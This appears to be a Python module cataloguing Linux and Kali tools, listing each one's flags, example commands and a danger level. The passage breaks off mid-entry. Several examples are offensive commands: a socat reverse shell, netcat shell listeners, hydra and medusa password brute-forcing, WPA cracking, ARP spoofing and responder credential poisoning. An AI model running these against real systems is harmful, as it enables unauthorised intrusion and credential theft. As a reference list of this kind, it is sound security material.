"""
Linux Tool Catalog — 150+ standard Linux tools + comprehensive Kali Linux security tools.
Section A: Core Linux utilities
Section B: Network / forensics / monitoring
Section C: Kali Linux security tools (all categories)
"""
from __future__ import annotations
from dataclasses import dataclass, field, asdict
from typing import List, Dict, Optional, Any
import json


@dataclass
class LinuxTool:
    name: str
    category: str
    description: str
    command: str
    common_flags: List[str] = field(default_factory=list)
    examples: List[Dict[str, str]] = field(default_factory=list)
    package: str = ""
    kali_only: bool = False
    tags: List[str] = field(default_factory=list)
    danger_level: str = "safe"   # safe / caution / dangerous
    man_url: str = ""

    def to_dict(self) -> Dict[str, Any]:
        return asdict(self)


# ─────────────────────────────────────────────────────────────────
# SECTION A — Core Linux Utilities (50 tools)
# ─────────────────────────────────────────────────────────────────
SECTION_A: List[LinuxTool] = [
    LinuxTool("ls","filesystem","List directory contents","ls",["-la","-lh","--color"],
              [{"desc":"Long list with hidden files","cmd":"ls -la"},{"desc":"Human sizes","cmd":"ls -lh"}],"coreutils",tags=["list","files"]),
    LinuxTool("cat","text","Concatenate and print files","cat",["-n","-A","-v"],
              [{"desc":"Print with line numbers","cmd":"cat -n file.txt"}],"coreutils",tags=["read","print"]),
    LinuxTool("grep","text","Search text with patterns","grep",["-r","-i","-n","-v","-E","-l","--color"],
              [{"desc":"Recursive case-insensitive","cmd":"grep -rin 'pattern' ./"}],"grep",tags=["search","pattern","regex"]),
    LinuxTool("find","filesystem","Find files and directories","find",
              ["-name","-type","-mtime","-size","-perm","-exec"],
              [{"desc":"Find SUID files","cmd":"find / -perm -4000 -type f 2>/dev/null"},
               {"desc":"World-writable dirs","cmd":"find / -type d -perm -o+w 2>/dev/null"}],"findutils",tags=["search","files"]),
    LinuxTool("awk","text","Pattern-scanning and processing language","awk",
              ["-F","-v","-f"],
              [{"desc":"Print second column","cmd":"awk '{print $2}' file"},
               {"desc":"CSV parse","cmd":"awk -F',' '{print $1}' file.csv"}],"gawk",tags=["text","process","parse"]),
    LinuxTool("sed","text","Stream editor for text transformation","sed",
              ["-i","-n","-e","-r"],
              [{"desc":"In-place replace","cmd":"sed -i 's/old/new/g' file"},
               {"desc":"Print lines 5-10","cmd":"sed -n '5,10p' file"}],"sed",tags=["text","replace","transform"]),
    LinuxTool("sort","text","Sort lines of text","sort",["-n","-r","-u","-k","-t"],
              [{"desc":"Numeric sort deduplicated","cmd":"sort -nu file"}],"coreutils",tags=["sort","text"]),
    LinuxTool("uniq","text","Report or omit repeated lines","uniq",["-c","-d","-u"],
              [{"desc":"Count occurrences","cmd":"sort file | uniq -c | sort -rn"}],"coreutils",tags=["deduplicate","count"]),
    LinuxTool("cut","text","Remove sections from each line","cut",["-d","-f","-c"],
              [{"desc":"Extract field 2 CSV","cmd":"cut -d',' -f2 file.csv"}],"coreutils",tags=["text","extract","fields"]),
    LinuxTool("tr","text","Translate or delete characters","tr",["-d","-s","-c"],
              [{"desc":"Lowercase","cmd":"echo 'HELLO' | tr '[:upper:]' '[:lower:]'"}],"coreutils",tags=["translate","transform"]),
    LinuxTool("head","text","Output first lines of files","head",["-n","-c"],
              [{"desc":"First 20 lines","cmd":"head -n 20 file"}],"coreutils",tags=["text","preview"]),
    LinuxTool("tail","text","Output last lines of files","tail",["-n","-f","-c"],
              [{"desc":"Follow log","cmd":"tail -f /var/log/syslog"}],"coreutils",tags=["text","log","follow"]),
    LinuxTool("wc","text","Print line, word, char, byte counts","wc",["-l","-w","-c","-m"],
              [{"desc":"Line count","cmd":"wc -l file"},{"desc":"Word count","cmd":"wc -w file"}],"coreutils",tags=["count","text"]),
    LinuxTool("diff","text","Compare files line by line","diff",["-u","-r","-y","-i"],
              [{"desc":"Unified diff","cmd":"diff -u old.txt new.txt"}],"diffutils",tags=["compare","diff"]),
    LinuxTool("tar","archive","Archive creation and extraction","tar",
              ["-czf","-xzf","-czv","-tf","--strip-components"],
              [{"desc":"Create gz archive","cmd":"tar -czf archive.tar.gz dir/"},
               {"desc":"Extract","cmd":"tar -xzf archive.tar.gz"}],"tar",tags=["archive","compress"]),
    LinuxTool("gzip","compression","Compress/decompress files","gzip",["-d","-k","-9","-l"],
              [{"desc":"Compress","cmd":"gzip -9 file"},{"desc":"Decompress","cmd":"gzip -d file.gz"}],"gzip",tags=["compress"]),
    LinuxTool("zip","archive","Package and compress files","zip",["-r","-e","-9","-j"],
              [{"desc":"Recursive zip","cmd":"zip -r out.zip dir/"}],"zip",tags=["archive","zip"]),
    LinuxTool("unzip","archive","Extract compressed files","unzip",["-l","-o","-d","-p"],
              [{"desc":"List contents","cmd":"unzip -l file.zip"}],"unzip",tags=["archive","extract"]),
    LinuxTool("chmod","permissions","Change file permissions","chmod",
              ["-R","u+x","o-rwx","750","644"],
              [{"desc":"Make executable","cmd":"chmod +x script.sh"},
               {"desc":"Secure private key","cmd":"chmod 600 ~/.ssh/id_rsa"}],"coreutils",tags=["permissions","security"],danger_level="caution"),
    LinuxTool("chown","permissions","Change file ownership","chown",["-R"],
              [{"desc":"Change owner","cmd":"chown user:group file"}],"coreutils",tags=["ownership"],danger_level="caution"),
    LinuxTool("cp","filesystem","Copy files and directories","cp",["-r","-p","-i","-v","-a"],
              [{"desc":"Recursive copy preserving attrs","cmd":"cp -a src/ dst/"}],"coreutils",tags=["copy","files"]),
    LinuxTool("mv","filesystem","Move or rename files","mv",["-i","-v","-n"],
              [{"desc":"Rename","cmd":"mv old.txt new.txt"}],"coreutils",tags=["move","rename"],danger_level="caution"),
    LinuxTool("rm","filesystem","Remove files or directories","rm",["-r","-f","-v","-i"],
              [{"desc":"Remove dir recursively","cmd":"rm -rf dir/"}],"coreutils",tags=["delete","remove"],danger_level="dangerous"),
    LinuxTool("mkdir","filesystem","Make directories","mkdir",["-p","-v"],
              [{"desc":"create nested dirs","cmd":"mkdir -p a/b/c"}],"coreutils",tags=["directory","create"]),
    LinuxTool("ln","filesystem","Create hard or symbolic links","ln",["-s","-f","-v"],
              [{"desc":"Create symlink","cmd":"ln -s /path/target link_name"}],"coreutils",tags=["link","symlink"]),
    LinuxTool("ps","process","Report process status","ps",["-aux","--forest","-ef","-o"],
              [{"desc":"All processes","cmd":"ps aux"},{"desc":"Tree view","cmd":"ps --forest -e"}],"procps",tags=["process","monitor"]),
    LinuxTool("kill","process","Send signal to process","kill",["-9","-15","-l"],
              [{"desc":"Force kill","cmd":"kill -9 <PID>"}],"util-linux",tags=["process","kill"],danger_level="caution"),
    LinuxTool("top","monitoring","Interactive process viewer","top",["-b","-n","-u","-p"],
              [{"desc":"Batch mode one iteration","cmd":"top -bn1"}],"procps",tags=["monitor","cpu","memory"]),
    LinuxTool("htop","monitoring","Interactive process viewer (enhanced)","htop",["-u","-p"],
              [{"desc":"Filter by user","cmd":"htop -u www-data"}],"htop",tags=["monitor","ui"]),
    LinuxTool("df","filesystem","Disk space usage","df",["-h","-T","-i"],
              [{"desc":"Human-readable","cmd":"df -h"}],"coreutils",tags=["disk","space"]),
    LinuxTool("du","filesystem","Directory disk usage","du",["-sh","--max-depth"],
              [{"desc":"Top 10 dirs","cmd":"du -sh ./* | sort -rh | head -10"}],"coreutils",tags=["disk","size"]),
    LinuxTool("free","monitoring","Display memory usage","free",["-h","-m","-s"],
              [{"desc":"Human readable","cmd":"free -h"}],"procps",tags=["memory","monitor"]),
    LinuxTool("lsof","monitoring","List open files","lsof",["-i","-p","-u","-n"],
              [{"desc":"Open TCP connections","cmd":"lsof -i tcp"},{"desc":"Files by PID","cmd":"lsof -p <PID>"}],"lsof",tags=["files","network","monitor"]),
    LinuxTool("strace","debugging","Trace system calls and signals","strace",["-p","-e","-o","-s","-f"],
              [{"desc":"Attach to running PID","cmd":"strace -p <PID>"},
               {"desc":"Log to file","cmd":"strace -o out.txt ./binary"}],"strace",tags=["debug","syscall","tracing"]),
    LinuxTool("ltrace","debugging","Trace library calls","ltrace",["-p","-o","-l"],
              [{"desc":"Trace program","cmd":"ltrace ./binary"}],"ltrace",tags=["debug","library","tracing"]),
    LinuxTool("strings","reverse_engineering","Print printable strings from binary","strings",["-n","-a","-t"],
              [{"desc":"Min 6 chars with offset","cmd":"strings -n 6 -t x binary"}],"binutils",tags=["binary","strings","re"]),
    LinuxTool("xxd","reverse_engineering","Hex dump or reverse","xxd",["-l","-s","-r","-b"],
              [{"desc":"Hex dump","cmd":"xxd file.bin"},{"desc":"Reverse patch","cmd":"xxd -r input.hex binary"}],"vim",tags=["hex","binary","re"]),
    LinuxTool("od","reverse_engineering","Dump files in octal or other formats","od",["-x","-c","-A"],
              [{"desc":"Hex chars","cmd":"od -Ax -t x1z file"}],"coreutils",tags=["hex","binary"]),
    LinuxTool("base64","encoding","Encode/decode base64","base64",["-d","-w"],
              [{"desc":"Encode","cmd":"base64 file.txt"},{"desc":"Decode","cmd":"base64 -d encoded.txt"}],"coreutils",tags=["encode","decode","base64"]),
    LinuxTool("openssl","crypto","Cryptography toolkit","openssl",
              ["enc","dgst","genrsa","req","x509","s_client","s_server","rand","pkcs12"],
              [{"desc":"Hash file SHA256","cmd":"openssl dgst -sha256 file"},
               {"desc":"Encrypt AES","cmd":"openssl enc -aes-256-cbc -in plain.txt -out cipher.enc -k pass"},
               {"desc":"Test TLS","cmd":"openssl s_client -connect host:443"}],"openssl",tags=["crypto","tls","hash","cert"],danger_level="caution"),
    LinuxTool("ssh","remote","OpenSSH client","ssh",["-i","-L","-R","-D","-N","-f","-J","-o"],
              [{"desc":"Connect with key","cmd":"ssh -i key.pem user@host"},
               {"desc":"Local tunnel","cmd":"ssh -L 8080:localhost:80 user@host"},
               {"desc":"SOCKS proxy","cmd":"ssh -D 1080 -Nf user@host"}],"openssh-client",tags=["ssh","tunnel","remote"]),
    LinuxTool("scp","file_transfer","Secure copy over SSH","scp",["-r","-P","-i","-C"],
              [{"desc":"Upload file","cmd":"scp file.txt user@host:/remote/path/"}],"openssh-client",tags=["copy","ssh","transfer"]),
    LinuxTool("rsync","file_transfer","Remote file synchronisation","rsync",
              ["-avz","--progress","--delete","--exclude","-e"],
              [{"desc":"Sync dir over SSH","cmd":"rsync -avz -e ssh src/ user@host:dst/"}],"rsync",tags=["sync","backup","transfer"]),
    LinuxTool("curl","http","Transfer data with URLs","curl",
              ["-X","-H","-d","-o","-L","-k","-b","-c","-u","--proxy","--resolve","--data-urlencode"],
              [{"desc":"GET request","cmd":"curl -sL https://example.com"},
               {"desc":"POST JSON","cmd":"curl -X POST -H 'Content-Type: application/json' -d '{\"key\":\"val\"}' URL"},
               {"desc":"With cookies","cmd":"curl -b cookies.txt -c cookies.txt URL"}],"curl",tags=["http","web","api","download"]),
    LinuxTool("wget","http","Non-interactive network downloader","wget",
              ["-r","-q","-N","--mirror","--no-check-certificate"],
              [{"desc":"Mirror site","cmd":"wget --mirror -p --no-parent https://example.com/"}],"wget",tags=["download","http","mirror"]),
    LinuxTool("nc","network","Netcat — networking utility","nc",
              ["-l","-p","-e","-v","-u","-z","-w"],
              [{"desc":"Listen on port","cmd":"nc -lvnp 4444"},
               {"desc":"Port scan","cmd":"nc -zv host 20-80"},
               {"desc":"Reverse shell listener","cmd":"nc -lvnp 4444"}],"netcat-openbsd",tags=["netcat","shell","scan","network"],danger_level="caution"),
    LinuxTool("socat","network","Multipurpose relay utility","socat",
              ["TCP-LISTEN","TCP-CONNECT","OPENSSL","EXEC","PTY"],
              [{"desc":"TCP relay","cmd":"socat TCP-LISTEN:8080,fork TCP:127.0.0.1:80"},
               {"desc":"PTY shell","cmd":"socat tcp-connect:host:4444 exec:bash,pty,stderr,setsid,sigint,sane"}],"socat",tags=["relay","tunnel","shell"],danger_level="caution"),
    LinuxTool("python3","scripting","Python 3 interpreter","python3",["-c","-m","-u"],
              [{"desc":"HTTP server","cmd":"python3 -m http.server 8080"},
               {"desc":"One-liner","cmd":"python3 -c 'import sys; print(sys.version)'"}],"python3",tags=["scripting","python","http"]),
    LinuxTool("jq","json","JSON processor","jq",["-r","-c",".","select","map",".[]"],
              [{"desc":"Pretty print","cmd":"cat file.json | jq ."},
               {"desc":"Extract field","cmd":"jq '.users[].name' file.json"}],"jq",tags=["json","parse","filter"]),
    LinuxTool("cron","scheduling","Job scheduler (crontab)","crontab",["-l","-e","-r","-u"],
              [{"desc":"List jobs","cmd":"crontab -l"},{"desc":"Edit crontab","cmd":"crontab -e"}],"cron",tags=["schedule","automation"],danger_level="caution"),
]

# ─────────────────────────────────────────────────────────────────
# SECTION B — Network / Forensics / System (50 tools)
# ─────────────────────────────────────────────────────────────────
SECTION_B: List[LinuxTool] = [
    LinuxTool("nmap","network_scanning","Network exploration and security auditing","nmap",
              ["-sV","-sC","-p-","-A","-O","--script","-oX","-oN","--open"],
              [{"desc":"Full verbose scan","cmd":"nmap -sV -sC -p- -A target"},
               {"desc":"Top ports service detect","cmd":"nmap -sV --top-ports 100 target"},
               {"desc":"Vuln scripts","cmd":"nmap --script vuln target"}],"nmap",tags=["scan","port","service","recon"]),
    LinuxTool("masscan","network_scanning","Ultra-fast mass port scanner","masscan",
              ["-p","--rate","--banners","-oX"],
              [{"desc":"Fast scan","cmd":"masscan -p1-65535 --rate=10000 10.0.0.0/24"}],"masscan",tags=["scan","fast","mass"],danger_level="caution"),
    LinuxTool("netstat","network","Network statistics","netstat",["-tulpn","-an","-r"],
              [{"desc":"Listening ports","cmd":"netstat -tulpn"}],"net-tools",tags=["network","ports","connections"]),
    LinuxTool("ss","network","Socket statistics (replacement for netstat)","ss",["-tulpn","-an","-4","-6"],
              [{"desc":"Listening TCP","cmd":"ss -tlnp"}],"iproute2",tags=["network","sockets","modern"]),
    LinuxTool("ip","network","Show/manipulate routing, devices, tunnels","ip",
              ["addr","route","link","neigh","tunnel","rule"],
              [{"desc":"Show interfaces","cmd":"ip addr show"},{"desc":"Routing table","cmd":"ip route show"}],"iproute2",tags=["network","routing","interface"]),
    LinuxTool("iptables","firewall","IPv4 packet filter administration","iptables",
              ["-L","-A","-D","-I","-F","-P","--dport","--sport","-j","-s"],
              [{"desc":"List rules","cmd":"iptables -L -n -v"},{"desc":"Drop port","cmd":"iptables -A INPUT -p tcp --dport 8080 -j DROP"}],"iptables",tags=["firewall","network","filter"],danger_level="dangerous"),
    LinuxTool("tcpdump","packet_capture","Dump network traffic","tcpdump",
              ["-i","-w","-r","-n","-v","-X","host","port","and","or"],
              [{"desc":"Capture to file","cmd":"tcpdump -i eth0 -w capture.pcap"},
               {"desc":"HTTP traffic","cmd":"tcpdump -i eth0 -An port 80"}],"tcpdump",tags=["capture","sniff","pcap"],danger_level="caution"),
    LinuxTool("tshark","packet_capture","Wireshark CLI packet analyser","tshark",
              ["-r","-w","-f","-Y","-T","fields","-e"],
              [{"desc":"Read pcap filter HTTP","cmd":"tshark -r cap.pcap -Y http"},
               {"desc":"Extract fields","cmd":"tshark -r cap.pcap -T fields -e ip.src -e http.host"}],"tshark",tags=["pcap","analyse","wireshark"],danger_level="caution"),
    LinuxTool("arp-scan","network_scanning","ARP host discovery","arp-scan",["--localnet","--interface"],
              [{"desc":"Scan local network","cmd":"arp-scan --localnet"}],"arp-scan",tags=["arp","discover","lan"]),
    LinuxTool("arping","network","Send ARP requests","arping",["-c","-I","-A"],
              [{"desc":"Ping via ARP","cmd":"arping -c 3 -I eth0 192.168.1.1"}],"arping",tags=["arp","network"]),
    LinuxTool("traceroute","network","Print route packets take to host","traceroute",["-n","-I","-T","-m"],
              [{"desc":"ICMP trace","cmd":"traceroute -I 8.8.8.8"}],"traceroute",tags=["routing","network","trace"]),
    LinuxTool("mtr","network","Network diagnostic (combines ping + traceroute)","mtr",["-n","--report","--tcp"],
              [{"desc":"Report mode","cmd":"mtr --report google.com"}],"mtr",tags=["network","diagnostic","trace"]),
    LinuxTool("dig","dns","DNS lookup utility","dig",
              ["@server","ANY","MX","TXT","NS","AAAA","AXFR","+short","+noall","+answer"],
              [{"desc":"All records","cmd":"dig ANY example.com +noall +answer"},
               {"desc":"Zone transfer","cmd":"dig axfr example.com @ns1.example.com"},
               {"desc":"Trace resolution","cmd":"dig +trace example.com"}],"dnsutils",tags=["dns","lookup","recon"]),
    LinuxTool("host","dns","DNS lookup utility (simple)","host",["-a","-t","-l"],
              [{"desc":"All types","cmd":"host -a example.com"},{"desc":"Zone transfer","cmd":"host -l example.com ns1.example.com"}],"dnsutils",tags=["dns","lookup"]),
    LinuxTool("nslookup","dns","Query internet name servers","nslookup",[],
              [{"desc":"Interactive","cmd":"nslookup example.com"}],"dnsutils",tags=["dns","lookup"]),
    LinuxTool("dnsenum","recon","DNS enumeration tool","dnsenum",["--dnsserver","--enum","-f","--threads"],
              [{"desc":"Full enum","cmd":"dnsenum example.com"}],"dnsenum",kali_only=True,tags=["dns","enum","recon"]),
    LinuxTool("fierce","recon","DNS reconnaissance tool","fierce",["--domain","--dns-servers","--wordlist"],
              [{"desc":"Domain recon","cmd":"fierce --domain example.com"}],"fierce",tags=["dns","recon"]),
    LinuxTool("whois","recon","Domain registration lookup","whois",[],
              [{"desc":"Domain info","cmd":"whois example.com"}],"whois",tags=["osint","domain","recon"]),
    LinuxTool("nikto","web_scanning","Web server scanner","nikto",["-h","-p","-ssl","-Tuning","-o","-Format"],
              [{"desc":"Scan target","cmd":"nikto -h https://target.com"},
               {"desc":"Save report","cmd":"nikto -h target.com -o report.html -Format html"}],"nikto",kali_only=True,tags=["web","scan","vulnerabilities"]),
    LinuxTool("gobuster","web_fuzzing","Directory/DNS/vhost brute-force","gobuster",
              ["dir","dns","vhost","-w","-u","-t","-x","-o","--status-codes"],
              [{"desc":"Dir brute-force","cmd":"gobuster dir -u http://target.com -w /usr/share/wordlists/dirb/common.txt"},
               {"desc":"DNS brute","cmd":"gobuster dns -d example.com -w subdomains.txt"}],"gobuster",kali_only=True,tags=["web","fuzz","brute-force","directories"]),
    LinuxTool("feroxbuster","web_fuzzing","Fast, recursive content discovery","feroxbuster",
              ["-u","-w","-x","--depth","--threads","--filter-status","-o"],
              [{"desc":"Recursive discovery","cmd":"feroxbuster -u http://target.com -w wordlist.txt -r"}],"feroxbuster",kali_only=True,tags=["web","fuzz","recursive"]),
    LinuxTool("wfuzz","web_fuzzing","Web application fuzzer","wfuzz",
              ["-c","-w","-z","--hc","--sc","FUZZ","-b","-H"],
              [{"desc":"Fuzz directory","cmd":"wfuzz -c -z file,wordlist.txt http://target.com/FUZZ"},
               {"desc":"POST fuzz","cmd":"wfuzz -c -z file,wordlist.txt -d 'user=FUZZ&pass=pass' http://target.com/login"}],"wfuzz",kali_only=True,tags=["fuzz","web","injection"]),
    LinuxTool("hydra","brute_force","Fast online password cracking","hydra",
              ["-l","-L","-p","-P","-t","-f","-V","http-post-form","ssh","ftp","smb","rdp"],
              [{"desc":"SSH brute force","cmd":"hydra -l admin -P wordlist.txt ssh://target"},
               {"desc":"HTTP form","cmd":"hydra -l admin -P wordlist.txt target http-post-form '/login:user=^USER^&pass=^PASS^:Invalid'"}],"hydra",kali_only=True,tags=["brute-force","password","online"],danger_level="dangerous"),
    LinuxTool("medusa","brute_force","Parallel password brute-force","medusa",
              ["-h","-U","-P","-M","-t","-f"],
              [{"desc":"SSH attack","cmd":"medusa -h target -U users.txt -P pass.txt -M ssh"}],"medusa",kali_only=True,tags=["brute-force","password"],danger_level="dangerous"),
    LinuxTool("john","password_cracking","John the Ripper password cracker","john",
              ["--wordlist","--rules","--format","--show","--incremental","--mask"],
              [{"desc":"Crack with wordlist","cmd":"john --wordlist=rockyou.txt hashes.txt"},
               {"desc":"Show cracked","cmd":"john --show hashes.txt"}],"john",tags=["password","crack","offline"],danger_level="caution"),
    LinuxTool("hashcat","password_cracking","GPU-based password recovery","hashcat",
              ["-m","-a","-w","--rules-file","--show","--attack-mode"],
              [{"desc":"MD5 wordlist","cmd":"hashcat -m 0 -a 0 hashes.txt rockyou.txt"},
               {"desc":"NTLM brute","cmd":"hashcat -m 1000 -a 3 hash.txt ?a?a?a?a?a?a"}],"hashcat",tags=["password","crack","gpu"],danger_level="caution"),
    LinuxTool("aircrack-ng","wireless","WEP/WPA/WPA2 password cracker","aircrack-ng",
              ["-w","-b","-e","-K","-r"],
              [{"desc":"Crack WPA with wordlist","cmd":"aircrack-ng -w rockyou.txt -b BSSID capture.cap"}],"aircrack-ng",kali_only=True,tags=["wireless","wifi","crack"],danger_level="dangerous"),
    LinuxTool("airmon-ng","wireless","Enable monitor mode on wireless interfaces","airmon-ng",
              ["start","stop","check"],
              [{"desc":"Enable monitor mode","cmd":"airmon-ng start wlan0"},
               {"desc":"Check interfering processes","cmd":"airmon-ng check kill"}],"aircrack-ng",kali_only=True,tags=["wireless","monitor","wifi"],danger_level="dangerous"),
    LinuxTool("airodump-ng","wireless","Capture packets and network recon","airodump-ng",
              ["-w","--bssid","--channel","--band"],
              [{"desc":"Capture WPA handshake","cmd":"airodump-ng --bssid AA:BB:CC:DD:EE:FF -c 6 -w handshake wlan0mon"}],"aircrack-ng",kali_only=True,tags=["wireless","capture","wifi"],danger_level="dangerous"),
    LinuxTool("bettercap","network_attacks","Swiss army knife for network attacks","bettercap",
              ["--no-history","--eval","wifi.recon","arp.spoof","net.probe"],
              [{"desc":"WiFi recon","cmd":"bettercap -eval 'wifi.recon on'"},
               {"desc":"ARP spoof","cmd":"bettercap -eval 'set arp.spoof.targets 192.168.1.1; arp.spoof on'"}],"bettercap",kali_only=True,tags=["mitm","arp","wifi","network"],danger_level="dangerous"),
    LinuxTool("responder","credential_capture","LLMNR/NBT-NS poisoner","responder",
              ["-I","-w","-v","-A"],
              [{"desc":"Start on interface","cmd":"responder -I eth0 -w -v"}],"responder",kali_only=True,tags=["llmnr","nbns","ntlm","credential"],danger_level="dangerous"),
    LinuxTool("volatility3","memory_forensics","Memory forensics framework","vol",
              ["-f","--os","windows.pslist","linux.bash","windows.netscan"],
              [{"desc":"Process list","cmd":"vol -f memory.dmp windows.pslist.PsList"},
               {"desc":"Network connections","cmd":"vol -f memory.dmp windows.netscan.NetScan"}],"volatility3",tags=["memory","forensics","malware","analysis"]),
    LinuxTool("binwalk","firmware_analysis","Firmware analysis and extraction","binwalk",
              ["-e","-M","--dd","-B","-A","-t"],
              [{"desc":"Extract all","cmd":"binwalk -eM firmware.bin"},
               {"desc":"Entropy analysis","cmd":"binwalk -E firmware.bin"}],"binwalk",tags=["firmware","extraction","binary","re"]),
    LinuxTool("foremost","forensics","File carving tool","foremost",
              ["-t","-i","-o","-v"],
              [{"desc":"Carve all types","cmd":"foremost -i disk.img -o output/"}],"foremost",kali_only=True,tags=["carving","forensics","recover"]),
    LinuxTool("autopsy","forensics","Digital forensics GUI platform","autopsy",[],
              [{"desc":"Launch GUI","cmd":"autopsy &"}],"autopsy",tags=["forensics","gui","disk","analysis"]),
    LinuxTool("exiftool","metadata","Read/write metadata in files","exiftool",
              ["-a","-u","-G","-json","-all=","-r"],
              [{"desc":"Read all metadata","cmd":"exiftool -a -u -G image.jpg"},
               {"desc":"Strip all metadata","cmd":"exiftool -all= image.jpg"}],"libimage-exiftool-perl",tags=["metadata","images","osint","forensics"]),
    LinuxTool("steghide","steganography","Embed/extract data in images/audio","steghide",
              ["embed","extract","-sf","-p","-cf"],
              [{"desc":"Embed file","cmd":"steghide embed -cf cover.jpg -ef secret.txt -p passphrase"},
               {"desc":"Extract","cmd":"steghide extract -sf image.jpg -p passphrase"}],"steghide",kali_only=True,tags=["steganography","hide","image"]),
    LinuxTool("stegsolve","steganography","Steganalysis GUI tool","stegsolve",[],
              [{"desc":"Run GUI","cmd":"java -jar stegsolve.jar"}],"stegsolve",kali_only=True,tags=["steg","image","analyse"]),
    LinuxTool("zsteg","steganography","Detect steganography in PNG/BMP files","zsteg",["-a","--all","--bits"],
              [{"desc":"All checks","cmd":"zsteg -a image.png"}],"zsteg",kali_only=True,tags=["steganography","png","detect"]),
    LinuxTool("gdb","debugging","GNU Debugger","gdb",["-q","-x","--args","--batch"],
              [{"desc":"Debug binary","cmd":"gdb -q ./binary"},{"desc":"Attach to process","cmd":"gdb -q -p <PID>"}],"gdb",tags=["debug","binary","reverse","exploit"]),
    LinuxTool("pwndbg","debugging","GDB plugin for exploit development","gdb (with pwndbg)",[],
              [{"desc":"Load pwndbg","cmd":"gdb ./binary  # pwndbg auto-loads"}],"pwndbg",tags=["gdb","exploit","pwn","debug"]),
    LinuxTool("pwntools","exploit_dev","Python framework for exploit development","python3 -c 'from pwn import *'",
              [],
              [{"desc":"Connect remote","cmd":"python3 -c \"from pwn import *; r=remote('target',4444); r.interactive()\""}],"python3-pwntools",tags=["exploit","pwn","rop","shellcode"]),
    LinuxTool("ropper","exploit_dev","Find ROP gadgets in binaries","ropper",["-f","--search","--chain"],
              [{"desc":"Find gadgets","cmd":"ropper -f binary --search 'pop rdi'"}],"ropper",kali_only=True,tags=["rop","gadgets","exploit","binary"]),
    LinuxTool("objdump","reverse_engineering","Display information from object files","objdump",
              ["-d","-M","-x","-s","-T","-j"],
              [{"desc":"Disassemble main","cmd":"objdump -d -M intel binary | grep -A 20 '<main>'"}],"binutils",tags=["disassemble","binary","re"]),
    LinuxTool("radare2","reverse_engineering","Advanced binary analysis framework","r2",
              ["-A","-d","-w","-q","--"],
              [{"desc":"Analyze and quit","cmd":"r2 -A -q binary"},
               {"desc":"Interactive","cmd":"r2 binary  # then: aaa, pdf @ main"}],"radare2",tags=["reverse","binary","debug","disassemble"]),
    LinuxTool("ghidra","reverse_engineering","NSA software reverse engineering suite","ghidra",[],
              [{"desc":"Launch GUI","cmd":"ghidra &"}],"ghidra",tags=["re","decompile","gui","binary"]),
    LinuxTool("sqlmap","sql_injection","Automatic SQL injection tool","sqlmap",
              ["-u","--data","--dbs","--tables","--dump","--os-shell","--batch","--level","--risk","--cookie"],
              [{"desc":"Test GET param","cmd":"sqlmap -u 'http://target.com/?id=1' --dbs --batch"},
               {"desc":"POST form","cmd":"sqlmap -u 'http://target.com/login' --data='user=a&pass=b' --dbs"}],"sqlmap",kali_only=True,tags=["sqli","web","database"],danger_level="dangerous"),
    LinuxTool("burpsuite","web_proxy","Web application security testing proxy","burpsuite",[],
              [{"desc":"Launch","cmd":"burpsuite &"}],"burpsuite",tags=["proxy","web","intercept","scan","gui"]),
    LinuxTool("zaproxy","web_proxy","OWASP Zed Attack Proxy","zaproxy",[],
              [{"desc":"Launch","cmd":"zaproxy &"}],"zaproxy",tags=["proxy","web","scan","owasp"]),
    LinuxTool("msfconsole","exploitation","Metasploit Framework console","msfconsole",
              ["-q","-x","-r"],
              [{"desc":"Quiet mode","cmd":"msfconsole -q"},{"desc":"Run script","cmd":"msfconsole -r script.rc -q"}],"metasploit-framework",kali_only=True,tags=["exploit","metasploit","post","payload"],danger_level="dangerous"),
]

# ─────────────────────────────────────────────────────────────────
# SECTION C — Kali Linux Specific Tools by Category (80+ tools)
# ─────────────────────────────────────────────────────────────────
SECTION_C: List[LinuxTool] = [
    # Information Gathering
    LinuxTool("maltego","osint","Interactive data mining / OSINT GUI","maltego",[],
              [{"desc":"Launch","cmd":"maltego &"}],"maltego",kali_only=True,tags=["osint","graph","intelligence","gui"]),
    LinuxTool("recon-ng","osint","Full-featured recon framework","recon-ng",["-r","-w","--no-check"],
              [{"desc":"Interactive","cmd":"recon-ng"},{"desc":"Run workspace","cmd":"recon-ng -r commands.txt"}],"recon-ng",kali_only=True,tags=["osint","recon","modules"]),
    LinuxTool("theHarvester","osint","Gather emails/subdomains/hosts","theHarvester",
              ["-d","-b","-l","-f"],
              [{"desc":"Gather via all sources","cmd":"theHarvester -d example.com -b all -l 500"}],"theharvester",kali_only=True,tags=["osint","email","subdomain","passive"]),
    LinuxTool("spiderfoot","osint","Automated OSINT collection","spiderfoot",["-s","-t","-o","-l"],
              [{"desc":"Scan target","cmd":"spiderfoot -s example.com -t all"}],"spiderfoot",kali_only=True,tags=["osint","automated","recon"]),
    LinuxTool("shodan","osint","Search engine for internet-connected devices","shodan",
              ["search","host","info","stats"],
              [{"desc":"Search for Apache","cmd":"shodan search apache"},{"desc":"Host lookup","cmd":"shodan host 8.8.8.8"}],"shodan",kali_only=True,tags=["osint","iot","internet","scan"]),
    LinuxTool("dmitry","osint","Deepmagic information gathering tool","dmitry",
              ["-w","-s","-e","-p","-f"],
              [{"desc":"Full recon","cmd":"dmitry -winsepfb -o report.txt target.com"}],"dmitry",kali_only=True,tags=["recon","subdomain","email","osint"]),
    LinuxTool("dnsrecon","recon","DNS reconnaissance","dnsrecon",
              ["-d","-t","axfr","std","brt","srv","rvl"],
              [{"desc":"Standard enum","cmd":"dnsrecon -d example.com -t std"},
               {"desc":"Zone transfer","cmd":"dnsrecon -d example.com -t axfr"}],"dnsrecon",kali_only=True,tags=["dns","recon","zone-transfer"]),
    # Vulnerability Analysis
    LinuxTool("openvas","vuln_scanning","Open Vulnerability Assessment Scanner","openvas",[],
              [{"desc":"Start services","cmd":"gvm-start"}],"openvas",kali_only=True,tags=["vulnerability","scan","assessment"]),
    LinuxTool("lynis","audit","Security auditing tool for Linux","lynis",
              ["audit","system","--quick","--report-file"],
              [{"desc":"Full system audit","cmd":"lynis audit system --quick"}],"lynis",tags=["audit","hardening","linux","compliance"]),
    LinuxTool("linpeas","privilege_escalation","Linux Privilege Escalation Auditing Script","linpeas.sh",[],
              [{"desc":"Run scan","cmd":"./linpeas.sh | tee linpeas.out"}],"peass-ng",kali_only=True,tags=["privilege-escalation","linux","enum"],danger_level="caution"),
    LinuxTool("winpeas","privilege_escalation","Windows PE auditing script","winpeas.exe",[],
              [{"desc":"Run","cmd":"winpeas.exe > out.txt"}],"peass-ng",kali_only=True,tags=["privilege-escalation","windows","enum"]),
    LinuxTool("linux-exploit-suggester","privilege_escalation","Kernel exploit suggester","lse.sh",
              ["--kernelspace-only","--userspace-only"],
